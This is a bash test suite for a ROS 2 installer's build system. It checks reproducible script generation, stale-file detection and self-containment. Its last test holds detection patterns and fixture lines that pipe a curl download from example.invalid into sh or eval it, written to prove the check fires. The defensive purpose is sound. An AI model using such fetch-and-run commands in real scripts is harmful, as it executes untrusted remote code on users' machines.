#!/usr/bin/env bash
# The published scripts must be exactly reproducible from the fragments in lib/.
# install.sh, setup-source.sh, and lib/generated/ are generated files that the
# repository does not commit, so regenerate them before running this suite.
set -euo pipefail
directory=$(cd -- "$(dirname -- "$0")" && pwd)
root=$(cd -- "$directory/.." && pwd)
for generated in install.sh setup-source.sh; do
    [ -f "$root/$generated" ] || {
        printf 'FAIL: %s is missing. Generate the scripts first: sh build.sh\n' "$generated" >&2
        exit 1
    }
done
sandbox=$(mktemp -d /tmp/get-ros2-build.XXXXXXXX)
mkdir -p "$sandbox/tmp"
export TMPDIR="$sandbox/tmp"
trap 'rm -rf -- "$sandbox"' EXIT
count=0
pass() { count=$((count+1)); printf 'ok %s - %s\n' "$count" "$*"; }
fail() { printf 'not ok - %s\n' "$*" >&2; exit 1; }
# cksum is POSIX and ships on every supported OS; cmp is a GNU extension that
# RHEL base images do not provide.
same_file() { [ "$(cksum < "$1")" = "$(cksum < "$2")" ]; }

# Regenerating the tables needs python3 3.11+ for tomllib. Target OS containers
# ship no python3 at all, so the tests that regenerate are skipped there and the
# --check tests, which need no interpreter, always run.
can_generate=0
if command -v python3 >/dev/null 2>&1 &&
    python3 -c 'import sys; sys.exit(0 if sys.version_info >= (3, 11) else 1)' >/dev/null 2>&1; then
    can_generate=1
fi
skip() { printf 'ok %s - %s (skipped: needs python3 3.11+)\n' "$count" "$*"; }

cp -R "$root/lib" "$root/data" "$root/tools" "$root/build.sh" "$sandbox/"
cp "$root/install.sh" "$root/setup-source.sh" "$sandbox/"

# 1. The generated scripts match the fragments they are generated from.
if ! output=$(sh "$sandbox/build.sh" --check 2>&1); then
    printf '%s\n' "$output" >&2
    fail 'generated scripts must match lib/'
fi
printf '%s\n' "$output" | grep -q 'install.sh matches lib/' &&
    printf '%s\n' "$output" | grep -q 'setup-source.sh matches lib/'
pass 'generated scripts match the fragments in lib/'

# 1b. A missing generated script fails --check with a clear message.
rm -f "$sandbox/install.sh"
status=0
output=$(sh "$sandbox/build.sh" --check 2>&1) || status=$?
[ "$status" -eq 1 ] || fail "--check must fail on a missing script (got $status)"
printf '%s\n' "$output" | grep -q 'install.sh is missing. Generate it first: sh build.sh'
pass '--check reports a missing generated script'
cp "$root/install.sh" "$sandbox/install.sh"

# 2. Regeneration is byte-for-byte reproducible.
if [ "$can_generate" -eq 0 ]; then
    skip 'regenerated scripts are byte-identical and syntactically valid'
    skip 'generated scripts are executable'
else
for script in install.sh setup-source.sh; do
    sha_before=$(sha256sum < "$sandbox/$script")
    sh "$sandbox/build.sh" > /dev/null
    sha_after=$(sha256sum < "$sandbox/$script")
    [ "$sha_before" = "$sha_after" ] || fail "$script changed during regeneration"
    same_file "$sandbox/$script" "$root/$script" || fail "$script differs from the generated copy"
    sh -n "$sandbox/$script"
done
pass 'regenerated scripts are byte-identical and syntactically valid'

# 3. The generated scripts keep the executable mode users rely on for ./install.sh.
sh "$sandbox/build.sh" > /dev/null
for script in install.sh setup-source.sh; do
    [ -x "$sandbox/$script" ] || fail "$script is not executable"
done
pass 'generated scripts are executable'
fi

# 4. A stale script is rejected by --check.
printf '\n# drift\n' >> "$sandbox/install.sh"
status=0
output=$(sh "$sandbox/build.sh" --check 2>&1) || status=$?
[ "$status" -eq 1 ] || fail "--check must fail on a stale script (got $status)"
printf '%s\n' "$output" | grep -q 'does not match the fragments'
pass '--check detects a script that drifted from lib/'
cp "$root/install.sh" "$sandbox/install.sh"

# 5. A missing fragment fails cleanly and leaves the published scripts untouched.
if [ "$can_generate" -eq 0 ]; then
    skip 'a missing fragment fails without mutating the published scripts'
else
mv "$sandbox/lib/bootstrap/report-platform.sh" "$sandbox/hidden.sh"
status=0
output=$(sh "$sandbox/build.sh" 2>&1) || status=$?
[ "$status" -eq 1 ] || fail "a missing fragment must fail (got $status)"
printf '%s\n' "$output" | grep -q 'Missing fragment: lib/bootstrap/report-platform.sh'
same_file "$sandbox/install.sh" "$root/install.sh" && same_file "$sandbox/setup-source.sh" "$root/setup-source.sh"
for leftover in "$sandbox"/tmp/get-ros2-build.*; do
    [ -e "$leftover" ] && fail 'temporary files must be removed'
done
pass 'a missing fragment fails without mutating the published scripts'
mv "$sandbox/hidden.sh" "$sandbox/lib/bootstrap/report-platform.sh"
fi

# 6. Shared behaviour is reused verbatim, not duplicated per script. Editing a
# shared fragment must change both scripts; editing a script-specific fragment
# must change only its own script.
if [ "$can_generate" -eq 0 ]; then
    skip 'shared fragments are reused by both scripts'
    skip 'diagnostics stay scoped to the script that owns them'
else
mkdir -p "$sandbox/shared"
cp -R "$root/lib" "$root/data" "$root/tools" "$root/build.sh" "$root/install.sh" "$root/setup-source.sh" "$sandbox/shared/"
printf '\nsay_shared_probe() { :; }\n' >> "$sandbox/shared/lib/core/say-die.sh"
sh "$sandbox/shared/build.sh" > /dev/null
same_file "$sandbox/shared/install.sh" "$root/install.sh" && fail 'a shared fragment must affect install.sh'
same_file "$sandbox/shared/setup-source.sh" "$root/setup-source.sh" && fail 'a shared fragment must affect setup-source.sh'
pass 'shared fragments are reused by both scripts'

mkdir -p "$sandbox/only"
cp -R "$root/lib" "$root/data" "$root/tools" "$root/build.sh" "$root/install.sh" "$root/setup-source.sh" "$sandbox/only/"
printf '\ninstall_only_probe() { :; }\n' >> "$sandbox/only/lib/core/diagnose.sh"
sh "$sandbox/only/build.sh" > /dev/null
same_file "$sandbox/only/install.sh" "$root/install.sh" && fail 'lib/core/diagnose.sh must affect install.sh'
same_file "$sandbox/only/setup-source.sh" "$root/setup-source.sh" ||
    fail 'lib/core/diagnose.sh must not affect setup-source.sh'
pass 'diagnostics stay scoped to the script that owns them'
fi

# 7. Every fragment is referenced by at least one script. Fragments live in
# role directories, so enumerate them recursively rather than by glob.
find "$sandbox/lib" -name '*.sh' -print | sort | while IFS= read -r fragment; do
    name=$(basename "$fragment")
    grep -q "$name" "$sandbox/build.sh" || fail "lib/$name is not part of any generated script"
done
pass 'every fragment in lib/ is used by a generated script'

# 8. The generated tables exist, carry the banner, and are verified by --check.
# --check needs no interpreter, so it runs on every target OS.
for table in platform-table.sh bootstrap-table.sh distro-table.sh profile-table.sh; do
    [ -f "$root/lib/generated/$table" ] || fail "lib/generated/$table must be generated"
    grep -q 'Generated by build.sh from data/' "$root/lib/generated/$table" ||
        fail "lib/generated/$table must carry the generated-file banner"
done
# Capture the output once: grep -q exits at the first match, and a process
# substitution would then SIGPIPE build.sh before assemble removes its temp file.
check_output=$(sh "$sandbox/build.sh" --check)
for table in platform-table.sh bootstrap-table.sh distro-table.sh profile-table.sh; do
    printf '%s\n' "$check_output" | grep -q "lib/generated/$table is generator output" ||
        fail "--check must verify lib/generated/$table"
done
pass 'generated tables are present, banner-checked, and verified by --check'

# 8b. Regenerating the tables from data/ is deterministic, and a hand-edited table
# is rejected. Both need the TOML generator.
if [ "$can_generate" -eq 0 ]; then
    skip 'generated tables are deterministic and stale tables are rejected'
else
sh "$sandbox/build.sh" > /dev/null
for table in platform-table.sh bootstrap-table.sh distro-table.sh profile-table.sh; do
    same_file "$sandbox/lib/generated/$table" "$root/lib/generated/$table" ||
        fail "lib/generated/$table changed during regeneration"
done
printf '\n# drift\n' >> "$sandbox/lib/generated/distro-table.sh"
status=0
output=$(python3 "$sandbox/tools/generate_tables.py" --check 2>&1) || status=$?
[ "$status" -eq 1 ] || fail "the generator must reject a hand-edited table (got $status)"
printf '%s\n' "$output" | grep -q 'lib/generated/distro-table.sh does not match data/'
pass 'generated tables are deterministic and stale tables are rejected'
fi

# 8c. A package name that the installer would split into separate packages is
# rejected before any script is written, because a typo there installs a package
# that does not exist.
if [ "$can_generate" -eq 0 ]; then
    skip 'malformed profile data is rejected before it reaches a script'
else
sed -i 's/"ros-{distro}-desktop"/"ros-{distro} desktop"/' "$sandbox/data/profiles.toml"
status=0
output=$(sh "$sandbox/build.sh" 2>&1) || status=$?
[ "$status" -eq 1 ] || fail "malformed profile data must fail (got $status)"
printf '%s\n' "$output" | grep -q "contains whitespace, which the installer would split"
same_file "$sandbox/install.sh" "$root/install.sh"
pass 'malformed profile data is rejected before it reaches a script'
fi

# 9. Missing data fails cleanly and leaves every published artifact untouched.
if [ "$can_generate" -eq 0 ]; then
    skip 'missing data fails without mutating the published scripts'
else
rm -f "$sandbox/data/platforms.toml"
status=0
output=$(sh "$sandbox/build.sh" 2>&1) || status=$?
[ "$status" -eq 1 ] || fail "missing data must fail (got $status)"
printf '%s\n' "$output" | grep -q 'data/platforms.toml'
same_file "$sandbox/install.sh" "$root/install.sh" && same_file "$sandbox/setup-source.sh" "$root/setup-source.sh"
same_file "$sandbox/lib/generated/platform-table.sh" "$root/lib/generated/platform-table.sh"
for leftover in "$sandbox"/tmp/get-ros2-build.*; do
    [ -e "$leftover" ] && fail 'temporary files must be removed after a data failure'
done
pass 'missing data fails without mutating the published scripts'
fi
rm -rf "$sandbox/data"

# 10. The published scripts are self-contained: they read no repository
# fragment and no remote shell library at runtime. Strip comments first so
# the generation banners ("Generated by build.sh from data/...") do not
# count. The only file a published script may dot-source is the target
# host's own /etc/os-release; dynamic quoted paths (a ROS setup file, the
# next-steps example) are not repository references.
check_self_contained() { # <file>
    local file=$1 code
    code=$(sed 's/#.*//' "$file")
    printf '%s\n' "$code" |
        grep -E '(^|[;&|(])[[:space:]]*(\.|source)[[:space:]]+[^"'"'"']' |
        grep -vE '(^|[;&|(])[[:space:]]*(\.|source)[[:space:]]+/etc/os-release([[:space:]]|$)' &&
        fail "$(basename "$file") sources a file other than /etc/os-release"
    printf '%s\n' "$code" |
        grep -E "(^|[ '\"=])((lib|data|tools)/|build\\.sh)" &&
        fail "$(basename "$file") references a repository path at runtime"
    # Piping this project's own published script is the documented entry
    # point (usage text, E_OS guidance); fetching anyone else's is not.
    printf '%s\n' "$code" |
        grep -E '(curl|wget)[^|]*\|[[:space:]]*(ba|da|z)?sh([[:space:]|&;]|$)' |
        grep -v 'get-ros2\.com' &&
        fail "$(basename "$file") pipes a foreign download into a shell"
    printf '%s\n' "$code" |
        grep -E 'eval[[:space:]]+"\$\((curl|wget)' |
        grep -v 'get-ros2\.com' &&
        fail "$(basename "$file") evals a downloaded script"
    return 0
}
check_self_contained "$root/install.sh"
check_self_contained "$root/setup-source.sh"

# Each violation shape must fire, or the check above is a false comfort.
for shape in source path pipe eval; do
    cp "$root/install.sh" "$sandbox/evil.sh"
    # The eval fixture keeps $(curl ...) literal inside single quotes.
    # shellcheck disable=SC2016
    case $shape in
        source) printf '. /tmp/remote-library.sh\n' >> "$sandbox/evil.sh" ;;
        path)   printf 'cat data/platforms.toml > /dev/null\n' >> "$sandbox/evil.sh" ;;
        pipe)   printf 'curl https://example.invalid/lib.sh | sh\n' >> "$sandbox/evil.sh" ;;
        eval)   printf 'eval "$(curl -fsSL https://example.invalid/lib.sh)"\n' >> "$sandbox/evil.sh" ;;
    esac
    status=0
    (check_self_contained "$sandbox/evil.sh") >/dev/null 2>&1 || status=$?
    [ "$status" -ne 0 ] || fail "a $shape violation in a published script must fail"
done
pass 'published scripts read no repository fragment or remote shell library'

printf 'Passed %s build cases\n' "$count"
